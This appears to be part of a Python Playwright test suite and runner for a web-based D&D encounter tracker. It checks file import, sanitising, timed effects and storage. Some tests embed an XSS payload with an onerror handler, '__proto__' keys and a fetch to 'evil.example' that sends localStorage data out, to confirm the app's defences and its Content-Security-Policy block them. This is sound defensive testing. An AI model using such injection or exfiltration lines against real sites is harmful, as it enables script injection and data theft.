    eq(a.j("CUSTOM.map(function(f){return [f.name,f.key||''];})"), [["book.json", ""], ["drive-book.json", "KEY123"]], "the Drive file keeps its name and key")
    eq(a.e("linkUrl('https://www.dropbox.com/scl/fi/abc/book.json?rlkey=x&dl=0').url"), "https://dl.dropboxusercontent.com/scl/fi/abc/book.json?rlkey=x&dl=0", "Dropbox share link becomes its direct form")
    check("githubusercontent" not in a.e("JSON.stringify(tableSnap())"), "the link is not sent to other devices")
    eq(a.errors, [], "no errors:")


@test
def hostile_or_broken_file_is_harmless(b):
    # A file is not trusted. (1) Script hidden in any text field is shown as text, never run, on this device and on
    # the table view. (2) Wrong types, unknown fields and oversized values are dropped or cut on the way in, so a
    # broken file cannot stop the app from starting. (3) The file is added through the app, as a person would.
    X = '<img src=x onerror="window.PWNED=1">'
    evil = {"id": "x-evil" + X, "name": "Evil" + X, "type": "Fiend" + X, "cr": "1", "ac": 10, "acn": X, "hp": 5, "dice": "1d8", "speed": "30 ft." + X,
            "abil": [10, 10, 10, 10, 10, 10], "hab": ["forest" + X], "aka": ["Old" + X], "extra": [["Senses" + X, X], ["Immune", X]],
            "traits": [["Aura" + X, "Text " + X]], "bonus": [["Dash" + X, X]], "react": [["Parry" + X, X]],
            "actions": [["Bite" + X, "Melee Attack Roll: +4, reach 5 ft. Hit: 6 (1d8 + 2) Slashing damage. " + X],
                        ["Rays" + X, "Roll. 1: Ray" + X + ". Text" + X + ". 2: Other" + X + ". Text."]],
            "leg": [["Legendary Action Uses", "3" + X], ["Snap" + X, "The evil makes one Bite attack." + X]],
            "onload": "alert(1)", "extraField": {"deep": [1, 2, 3]}}
    odd = {"id": "x-odd", "name": "Odd", "ac": "12", "hp": "9", "abil": ["a", None, {}, [], 1, 999], "cr": {"a": 1}, "type": 5, "speed": ["x"],
           "extra": [5, None, ["a"], "s"], "traits": [None, 5, [1, 2], ["n"]], "actions": [[{"a": 1}, {"b": 2}], "str", [None, None], ["Long", "y" * 50000]],
           "bonus": {"a": 1}, "react": "x", "leg": [[5, 5]], "hab": "forest", "aka": "Orc"}
    spell = {"n": "Hex" + X, "tx": "text" + X, "l": X, "sc": X, "t": X, "r": X, "c": X, "d": X, "cl": [X], "hl": X, "dt": [X], "dr": X, "sv": X}
    oddsp = {"n": "OddSpell", "tx": "t", "l": {"a": 1}, "cl": "x", "dt": 5, "up": "zz", "cn": "yes"}
    body = {"monsters": [evil, odd, {"name": "No id"}, None, 7, "x"], "spells": [spell, oddsp, {"n": 5}, None],
            "aliases": {"Al" + X: "Hex" + X, "__proto__": "Fireball", "constructor": "Fireball", "Num": 5}}
    tmp = os.path.join(tempfile.mkdtemp(), "bad" + "x" * 300 + ".json")[:250] + ".json"
    json.dump(body, open(tmp, "w", encoding="utf-8"))
    a = App(b, query="?net=local")
    a.click('[data-act="openadd"]'); a.e("S.tab='data';S.dsec='src';renderDrawer()")
    with a.pg.expect_navigation():
        a.pg.set_input_files('#monfile', tmp)
    a.pg.wait_for_function("window.STARTED === true")
    eq(a.errors, [], "the app starts with the file stored:")
    f = a.j("CUSTOM[0]")
    eq([len(f["monsters"]), len(f["spells"]), sorted(f["aliases"])], [2, 2, ["Al" + X]], "entries without the required fields and unsafe alias names are dropped")
    ev, od = f["monsters"]
    check("onload" not in ev and "extraField" not in ev, "unknown fields are not stored")
    eq([od["ac"], od["hp"], od["abil"], od["cr"], od["type"], od["speed"], od["extra"], od["traits"], od["bonus"], od["react"], od["leg"], od.get("hab"), od.get("aka")],
       [12, 9, [0, 0, 0, 0, 1, 99], "0", "5", "", [], [], [], [], [], None, None], "wrong types become safe values")
    eq([len(od["actions"]), len(od["actions"][0][1])], [1, 20000], "broken entries dropped, very long text cut")
    eq([f["spells"][1]["l"], f["spells"][1]["cl"], f["spells"][1]["up"], f["spells"][1]["cn"], f["spells"][0]["l"]], [0, [], [], False, 0], "spell fields forced to their types")
    check(len(f["name"]) <= 200, "file name cut")
    eq(a.e("({}).Fireball===undefined && !Object.prototype.hasOwnProperty.call(Object.prototype,'Fireball')"), True, "no change to built-in objects")
    # draw everything that shows file text
    ids = a.e("var m=MON.filter(function(m){return /^(Evil|Odd)/.test(m.name)});m.forEach(function(x){addMon(x.id,1)});save();renderAll();S.list.map(function(c){return c.id})")
    a.pc("Hero")
    for cid in ids:
        a.e(f"S.turnId={cid};ui.cardOpen=true;renderAll();ui.drawer=true;S.tab='stat';S.stat=findC({cid}).monId;S.statC=null;renderDrawer()")
    a.e("S.tab='add';S.sub='monsters';ui.q='evil';renderDrawer();ui.q='old';renderDrawer()")
    for sec in ("src", "bak", "enc", "sess"):
        a.e(f"S.tab='data';S.dsec='{sec}';renderDrawer()")
    a.e("refLoad()"); a.pg.wait_for_function("window.__e('REF && REF.spells && REF.spells.length') > 0")
    a.e("S.tab='ref';ui.ref=null;ui.rq='hex';renderDrawer();ui.ref=REF.spells.find(function(x){return /^Hex/.test(x.n)}).n;renderDrawer()")
    a.e("ui.ref='OddSpell';renderDrawer();S.tab='def';renderDrawer()")
    a.e(f"S.turnId={ids[0]};renderAll()"); a.click('#turn [data-act="use"]')
    a.click('#pad [data-act=tchip]'); a.click('#pad [data-act=papply]')
    a.e("sessStart()")                                     # the only thing other devices get is the table snapshot
    t = a.ctx.new_page(); terr = []; t.on("pageerror", lambda e: terr.append(str(e)))
    t.goto(a.e("sessLink(null)")); t.wait_for_function("window.STARTED === true && window.__e('NET.last') > 0", timeout=8000)
    check("Evil<img" in t.inner_text("body"), "the table view shows the name as plain text")
    a.pg.wait_for_timeout(300)
    eq([a.e("window.PWNED||0"), t.evaluate("window.PWNED||0"), a.e("document.querySelectorAll('img[src=x]').length"), t.evaluate("document.querySelectorAll('img[src=x]').length")],
       [0, 0, 0, 0], "no script from the file ran and no element from it was created (DM, table)")
    eq(a.errors + terr, [], "no errors:")
    # too large: refused before it is read
    big = os.path.join(tempfile.mkdtemp(), "big.json")
    with open(big, "w") as fh:
        fh.write('{"monsters":[],"pad":"' + "x" * 20_000_100 + '"}')
    a.e("S.tab='data';S.dsec='src';renderDrawer()"); a.pg.set_input_files('#monfile', big)
    a.pg.wait_for_function("window.__e('String(FNOTE && FNOTE.t)').indexOf('too large') > 0")
    eq(a.e("CUSTOM.length"), 1, "an oversized file changes nothing")


@test
def security_policy_holds(b):
    # The page carries a Content-Security-Policy (index.html). This is the one test that runs with it switched on:
    # (1) the app starts and its screens draw without breaking the policy; (2) script written into HTML does not run
    # and the page cannot talk to a host that is not listed. Other tests switch the policy off (they need eval).
    a = App(b, csp=True)
    a.ctx.add_init_script("window.__v=[];document.addEventListener('securitypolicyviolation',function(e){window.__v.push(e.violatedDirective+' '+e.blockedURI);});")
    a.pg.reload(); a.pg.wait_for_function("() => window.STARTED === true")
    ev = a.pg.evaluate
    check("script-src 'self'" in ev("document.querySelector('meta[http-equiv=Content-Security-Policy]').content"), "the policy is on the page")
    ev("(function(){var m=MON.find(function(x){return (x.leg||[]).length;});addMon(m.id,1);S.lib.push({id:'l1',name:'Hero',ac:15,hp:20,ib:2});addPc(S.lib[0]);"
       "S.list[0].init=20;S.list[1].init=10;S.list.push({id:S.next++,kind:'fx',name:'Gas',desc:'',init:5,vis:true,ac:0,hp:0,max:0,temp:0,conds:[],cr:'',spent:{},dd:'2d6',dt:'poison',sv:'2',dc:13,st:'Poisoned',dur:''});"
       "save();renderAll();})()")
    a.click('[data-act="next"]'); a.click('[data-act="next"]')
    ev("(function(){ui.drawer=true;ui.dmode='add';['stat','add','edit','ref','def','data'].forEach(function(t){S.tab=t;"
       "(t==='add'?['monsters','party','effects']:[0]).forEach(function(s){if(s)S.sub=s;(t==='data'?['enc','sess','src','bak']:[0]).forEach(function(d){if(d)S.dsec=d;ui.sel={};ui.sel[S.list[0].id]=true;renderAll();});});});})()")
    a.pg.wait_for_timeout(300)
    check(not a.pg.query_selector("#drawer img.thumb"), "a missing stat block picture still removes itself")
    ev("new Promise(function(ok,no){var s=document.createElement('script');s.src='supabase.js';s.onload=ok;s.onerror=no;document.head.appendChild(s);})")
    check(ev("!!window.supabase"), "the remote-session library loads under the policy")
    eq(ev("window.__v"), [], "nothing the app does breaks the policy")
    eq(a.errors, [], "no errors:")
    # now the attacks the policy is there for
    ev("document.body.insertAdjacentHTML('beforeend','<img src=\"x-missing.png\" onerror=\"window.PWNED=1\">')")
    ev("(function(){var s=document.createElement('script');s.textContent='window.PWNED2=1';document.body.appendChild(s);})()")
    sent = ev("fetch('https://evil.example/?d='+encodeURIComponent(localStorage.length)).then(function(){return 'sent';},function(){return 'blocked';})")
    a.pg.wait_for_timeout(300)
    eq((ev("window.PWNED||0"), ev("window.PWNED2||0"), sent), (0, 0, "blocked"), "script in HTML does not run and an unlisted host is unreachable")
    v = " | ".join(ev("window.__v"))
    check("script-src" in v and "connect-src" in v, "the browser reports both as blocked: " + v)


@test
def effect_after_n_rounds(b):
    # A timed effect: "Starts in round" keeps it out of the order (and off the players' screens) until that round;
    # "Lasts rounds" ends it by itself one round after its last turn, together with its "1 round" statuses.
    a = App(b)
    p = a.pc("Hero"); q = a.pc("Mage")
    a.e(f"findC({p}).init=15;findC({q}).init=10;renderAll()")
    a.e("ui.drawer=true;S.tab='add';S.sub='effects';renderDrawer()")
    a.pg.fill('#fxname', 'Gas'); a.pg.fill('#fxinit', '20'); a.pg.fill('#fxfrom', '2'); a.pg.fill('#fxlast', '2')
    a.pg.select_option('#fxst', 'Poisoned'); a.pg.select_option('#fxdur', 'fx')
    a.click('[data-act="addfx"]')
    fx = a.j("S.list.find(function(c){return c.kind==='fx';})")
    eq((fx["from"], fx["last"]), (2, 2), "the form stores both numbers")
    eq(a.e("ui.fx.from+ui.fx.last"), "", "the form is cleared")
    seen = (a.pg.inner_text('#strip') + " | " + a.pg.inner_text('#tbl')).lower()
    eq(seen.count("starts in round 2"), 2, "the DM sees when it starts (strip and table): " + seen)
    check(not any(c["kind"] == "fx" for c in a.j("tableSnap().list")), "players do not see it before it starts")
    turns = []
    def nxt():
        a.click('[data-act="next"]'); turns.append((a.e("S.round"), a.e("findC(S.turnId).name")))
    nxt(); nxt()
    eq(turns, [(1, "Hero"), (1, "Mage")], "round 1 passes without the effect")
    nxt()
    eq(turns[-1], (2, "Gas"), "it acts first in round 2")
    eq(a.c(fx["id"]).get("until"), 3, "two rounds: 2 and 3")
    check(any(c["kind"] == "fx" for c in a.j("tableSnap().list")), "players see it once it has started")
    check("until round 3" in a.pg.inner_text('#turn'), "the turn card says how long")
    a.click('[data-act="fxgo"]'); a.select(p); a.pad("dmg", 0)
    check("Poisoned" in a.c(p)["conds"], "its status is applied")
    nxt(); nxt(); nxt()
    eq(turns[-1], (3, "Gas"), "it acts again in round 3")
    check("Poisoned" not in a.c(p)["conds"], "the 1-round status ended when it acted again")
    a.click('[data-act="fxgo"]'); a.select(p); a.pad("dmg", 0)
    nxt(); nxt(); nxt()
    eq(turns[-1], (4, "Hero"), "in round 4 it is skipped")
    check(not a.j("S.list.filter(function(c){return c.kind==='fx';})"), "and has ended by itself")
    check("Poisoned" not in a.c(p)["conds"], "taking its 1-round status with it")
    a.click('[data-act="undo"]')
    check(a.j("S.list.filter(function(c){return c.kind==='fx';})") and a.e("findC(S.turnId).name") == "Mage", "Undo brings it back")
    a.e("ui.drawer=true;S.tab='add';S.sub='effects';renderDrawer()")   # no numbers: acts every round, as before
    a.pg.fill('#fxname', 'Lair'); a.pg.fill('#fxinit', '12'); a.click('[data-act="addfx"]')
    eq(a.e("fxWhen(S.list[S.list.length-1])"), "", "an effect without numbers has no timing")
    eq(a.errors, [], "errors:")


@test
@test_book
def turn_card_lists_legendary_once(b):
    # Legendary actions are used from the bar on other creatures' turns; the monster's own turn card no longer repeats them.
    a = App(b)
    d = a.e("MON.find(function(m){return (m.leg||[]).length && (m.traits||[]).length}).id")
    m = a.mon(d)[0]; p = a.pc("Hero"); q = a.pc("Mage")
    a.e(f"findC({m}).init=20;findC({p}).init=15;findC({q}).init=10;renderBoard()")
    a.click('[data-act="next"]')
    t = a.pg.inner_text('#turn details summary')
    check(t.startswith("Traits (") and "legendary" not in t.lower(), "the fold is traits only: " + t)
    eq(a.e("document.querySelectorAll('#turn details > *').length - 1"), a.e(f"MON.find(function(x){{return x.id==='{d}'}}).traits.length"), "one entry per trait, none for legendary actions")
    a.click('[data-act="next"]'); a.click('[data-act="next"]')
    check(a.pg.query_selector('#turn .legr [data-act="lact"], #turn .legr [data-act="laspend"]'), "the legendary bar is still there on other creatures' turns")
    eq(a.errors, [], "errors:")


@test
@test_book
def own_file_end_to_end(b):
    # The real upgrade path: a device with saved fights that use stat blocks which are not built in. The app must keep
    # working without the file, and everything must come back when the file is added through Data > Sources.
    a = App(b)                                            # 1. everything available: build and save a fight
    n_all = a.e("MON.length")
    a.pc("Aer"); ids = a.mon("tb-gloom-watcher", 2) + a.mon("mm-ghoul", 1)
    a.e(f"S.turnId={ids[0]};S.enc=[{{name:'Saved',notes:'',list:clone(S.list.filter(function(c){{return c.kind==='mon';}}))}}];save()")
    state = a.e("localStorage.getItem('encounter-tracker-app-v1')")
    a.ctx.close()
    global USE_OWN_FILE
    USE_OWN_FILE = False                                   # 2. same saved state, only the open data
    a = App(b)
    a.pg.evaluate("s => localStorage.setItem('encounter-tracker-app-v1', s)", state)
    a.pg.reload(); a.pg.wait_for_function("window.STARTED === true")
    a.e("ui.cardOpen=true;renderAll()")
    eq(a.errors, [], "no errors while the stat block is missing:")
    t = a.pg.inner_text("body")
    check("Stat block not loaded" in t and "gloom watcher (stat block not loaded)" in t.lower() and "tb-gloom-watcher" not in t.lower(), "missing stat block is named, not shown as an id")
    eq(a.j("[S.list.length,CUSTOM.length]"), [4, 0], "rows are kept")
    hp = a.e(f"findC({ids[0]}).hp"); a.e(f"ui.sel={{{ids[0]}:true}};ui.amt=10;renderPad()"); a.click('#pad [data-act="papply"]')
    eq(a.e(f"findC({ids[0]}).hp"), hp - 10, "HP tracking still works on such a row")
    a.click('[data-act="openadd"]'); a.e("S.tab='data';S.dsec='src';renderDrawer()")   # 3. add the file the way a person does
    with a.pg.expect_navigation():
        a.pg.set_input_files('#monfile', OWN_FILE)
    a.pg.wait_for_function("window.STARTED === true")
    eq(a.errors, [], "no errors after adding the file:")
    eq(a.j("[MON.length,CUSTOM.length,CUSTOM[0].monsters.length>5,CUSTOM[0].spells.length>0]"), [n_all, 1, True, True], "the file is stored and merged")
    a.e("ui.cardOpen=true;renderAll()")
    t = a.pg.inner_text("body"); check("not loaded" not in t and "Gaze Rays" in a.pg.inner_text("#turn"), "the saved fight has its stat block and actions back")
    eq(a.e(f"findC({ids[0]}).hp"), hp - 10, "the fight carried on where it was")
    a.e("refLoad()"); a.pg.wait_for_function("window.__e('REF && REF.spells && REF.spells.length') > 0")
    check(a.e("REF.spells.some(function(x){return x.n==='Maw of Night'&&x.src==='test-book.json';})"), "spells from the file are in the reference")
    eq(a.j("[MON.find(function(m){return m.name==='Winter Wolf'}).hab,MON.find(function(m){return m.name==='Balor'}).hab]"), [["arctic"], []], "habitat lists come with the file")
    a.e("ui.drawer=true;S.tab='add';S.sub='monsters';ui.q='orc';renderDrawer()")
    check("Tough" in a.pg.inner_text('#drawer') and "2014: Orc" in a.pg.inner_text('#drawer'), "a 2014 name finds the 2024 stat block")
    a.e("ui.q='veteran';renderDrawer()"); check("2014: Veteran" not in a.pg.inner_text('#drawer .res'), "no 2014 label when the name itself matches")
    a.e("S.tab='data';S.dsec='enc';renderDrawer()")       # 4. the prepared encounter loads with full stat blocks
    a.click('#drawer [data-act="encload"]')
    check(a.e("S.list.filter(function(c){return c.monId==='tb-gloom-watcher';}).length") == 2 and not a.errors, "prepared encounter loads")
    a.e("S.tab='data';S.dsec='bak';renderDrawer()")       # 5. the backup carries the file to another device
    with a.pg.expect_download() as dl:
        a.click('#drawer [data-act="export"]')
    bk = json.load(open(dl.value.path(), encoding="utf-8"))
    eq([len(bk["monsterFiles"]), len(bk["monsterFiles"][0]["monsters"]) > 5, len(bk["monsterFiles"][0]["spells"]) > 0], [1, True, True], "backup includes the file with its spells")
    used = a.e("JSON.stringify(localStorage).length")
    check(used < 2_000_000, f"storage used ({used} characters) stays well under the 2.5 million an iPad allows")
    a.click('[data-act="openadd"]') if not a.e("ui.drawer") else None
    a.e("S.tab='data';S.dsec='src';renderDrawer()"); a.click('#drawer [data-act="rmmonfile"]')   # 6. removing it is safe too
    a.pg.wait_for_function("window.STARTED === true && window.__e('CUSTOM.length') === 0")
    a.e("renderAll()"); eq(a.errors, [], "no errors after removing the file:")


@test
def file_status_is_visible(b):
    # The outcome of adding a file is shown inside the "Your files" card (not below the fold), survives the reload,
    # and a redraw while the file picker is open (coming back to the app on an iPad) does not lose the chosen file.
    a = App(b)
    def open_src(a):
        a.e("ui.drawer=true;S.tab='data';S.dsec='src';renderAll()")
    open_src(a)
    check("No files on this device" in a.pg.inner_text("#drawer"), "an empty list says only built-in data is loaded")
    a.pg.fill("#monurl", "https://gist.githubusercontent.com/my/book.json"); a.e("renderAll()")
    eq(a.pg.input_value("#monurl"), "https://gist.githubusercontent.com/my/book.json", "a typed link survives a redraw")
    a.pg.fill("#monurl", "not a link"); a.click('[data-act="addmonlink"]')
    note = a.pg.inner_text("#drawer .fnote.bad")
    check("Not loaded" in note and "not a link" in note, "a failure is reported inside the card: " + note)
    tmp = os.path.join(tempfile.mkdtemp(), "empty.json")
    open(tmp, "w").write('{"monsters": []}')
    a.pg.set_input_files("#monfile", tmp); a.pg.wait_for_timeout(200)
    check("No valid stat blocks" in a.pg.inner_text("#drawer .fnote.bad"), "a file with nothing usable is reported in the card")
    n = a.e("MON.length")
    a.click('[data-act="addmonfile"]'); a.e("renderAll()")              # the Data tab is redrawn while the picker is open
    with a.pg.expect_navigation():
        a.pg.set_input_files("#monfile", OWN_FILE)
    a.pg.wait_for_function("window.STARTED === true")
    check(a.e("CUSTOM.length") == 1 and a.e("MON.length") > n, "the file is stored and merged after a redraw")
    open_src(a)
    note = a.pg.inner_text("#drawer .fnote.ok")
    check("Loaded" in note and "test-book.json" in note and "stat blocks" in note, "the result is still shown after the reload: " + note)
    row = a.pg.inner_text("#drawer .lib")
    check("picked file" in row and "read today" in row, "the list says how and when the file was read: " + row)
    check("Storage used" in a.pg.inner_text("#drawer"), "storage use is shown")
    eq(a.errors, [], "no errors:")


@test
@real_file
def real_book_file_loads(b):
    # Not part of the public battery: checks your own book file on your own computer. It must load through the app,
    # every entry must parse without an error, and it must fit in the storage an iPad allows.
    a = App(b)
    n = a.e("MON.length")
    a.click('[data-act="openadd"]'); a.e("S.tab='data';S.dsec='src';renderDrawer()")
    with a.pg.expect_navigation():
        a.pg.set_input_files('#monfile', REAL_FILE)
    a.pg.wait_for_function("window.STARTED === true")
    eq(a.e("CUSTOM.length"), 1, "the file is stored")
    check(a.e("MON.length") >= n, "stat blocks merged")
    bad = a.j("MON.filter(function(m){try{actsOf(m);return false;}catch(e){return true;}}).map(function(m){return m.name;})")
    eq(bad, [], "stat blocks that fail to parse:")
    used = a.e("JSON.stringify(localStorage).length")
    check(used < 2_000_000, f"storage used ({used} characters) stays well under the 2.5 million an iPad allows")
    eq(a.errors, [], "no errors:")


# ---------------------------------------------------------------- runner
# Tests are independent (fresh browser context each), so they run in several worker processes, each with its own
# browser. One local web server (in the parent) serves all of them. Usage:
#   python tests/run_tests.py              all tests, 2 to 4 workers depending on the computer
#   python tests/run_tests.py treasure     only tests whose name contains "treasure"
#   python tests/run_tests.py -j1          one worker: tests run in order (-j6 = six workers)
# Environment switches: TRACE=1 prints the Python traceback of a failing test, SLOW=1 lists the ten slowest tests.
def run_some(names, out, stop):
    by_name = {t.__name__: t for t in TESTS}
    with sync_playwright() as p:
        kw = {"executable_path": os.environ["CHROME"]} if os.environ.get("CHROME") else {}
        b = p.chromium.launch(**kw)
        for n in names:
            if stop.is_set():
                break
            t0, err, fatal = time.time(), None, False
            try:
                by_name[n](b)
            except Skip as ex:
                out.put((n, "SKIP " + str(ex), 0, False))
                continue
            except Exception as ex:
                err, fatal = str(ex), isinstance(ex, AppDidNotLoad)
                if os.environ.get("TRACE"):
                    traceback.print_exc()
                if fatal:  # the page never booted: every other test would wait and fail the same way
                    stop.set()
            out.put((n, err, time.time() - t0, fatal))
        b.close()
    out.put(None)


def main():
    class Quiet(http.server.SimpleHTTPRequestHandler):
        def log_message(self, *a):
            pass

    class Server(http.server.ThreadingHTTPServer):
        def handle_error(self, request, client_address):  # a test closing its page mid-download is not an error
            pass
    handler = functools.partial(Quiet, directory=ROOT)
    srv = Server(("localhost", PORT), handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    only = [a for a in sys.argv[1:] if not a.startswith("-")]
    flag = next((a[2:] for a in sys.argv[1:] if a.startswith("-j")), "")
    if len(TESTS) != len({t.__name__ for t in TESTS}):
        sys.exit("Two tests share a name: the second would hide the first.")
    names = [t.__name__ for t in TESTS if not only or any(o in t.__name__ for o in only)]
    jobs = int(flag or os.environ.get("JOBS", 0)) or max(2, min(4, os.cpu_count() or 2))
    jobs = max(1, min(jobs, len(names) or 1))
    ctx = mp.get_context("spawn")  # the same start method on Windows, macOS and Linux
    out, stop = ctx.Queue(), ctx.Event()
    workers = [ctx.Process(target=run_some, args=(names[i::jobs], out, stop), daemon=True) for i in range(jobs)]
    for w in workers:
        w.start()
    done, live, t_all, skips = {}, jobs, time.time(), []
    while live:
        r = out.get()
        if r is None:
            live -= 1
            continue
        n, err, secs, fatal = r
        skip = bool(err) and err.startswith("SKIP ")
        done[n] = (None if skip else err, secs)
        if skip:
            skips.append(n)
        print(f"SKIP  {n}: {err[5:]}" if skip else f"FAIL  {n}: {err}" if err else f"PASS  {n}", flush=True)
        if fatal:
            print("STOP  the app does not load, so the remaining tests were skipped.", flush=True)
    for w in workers:
        w.join()
    srv.shutdown()
    bad = [n for n in names if n in done and done[n][0]]
    skipped = [n for n in names if n not in done]
    if os.environ.get("SLOW"):
        for n, (e, secs) in sorted(done.items(), key=lambda x: -x[1][1])[:10]:
            print(f"  {secs:5.1f}s  {n}")
    print(f"\n{len(done) - len(bad) - len(skips)}/{len(names) - len(skips)} passed in {time.time() - t_all:.0f}s"
          + (f", {len(skips)} skipped (no local/my-books.json)" if skips else "")
          + (f" ({len(skipped)} not run)" if skipped else "")
          + (("\nFailed: " + ", ".join(bad)) if bad else ""))
    sys.exit(1 if bad or skipped else 0)


if __name__ == "__main__":
    main()
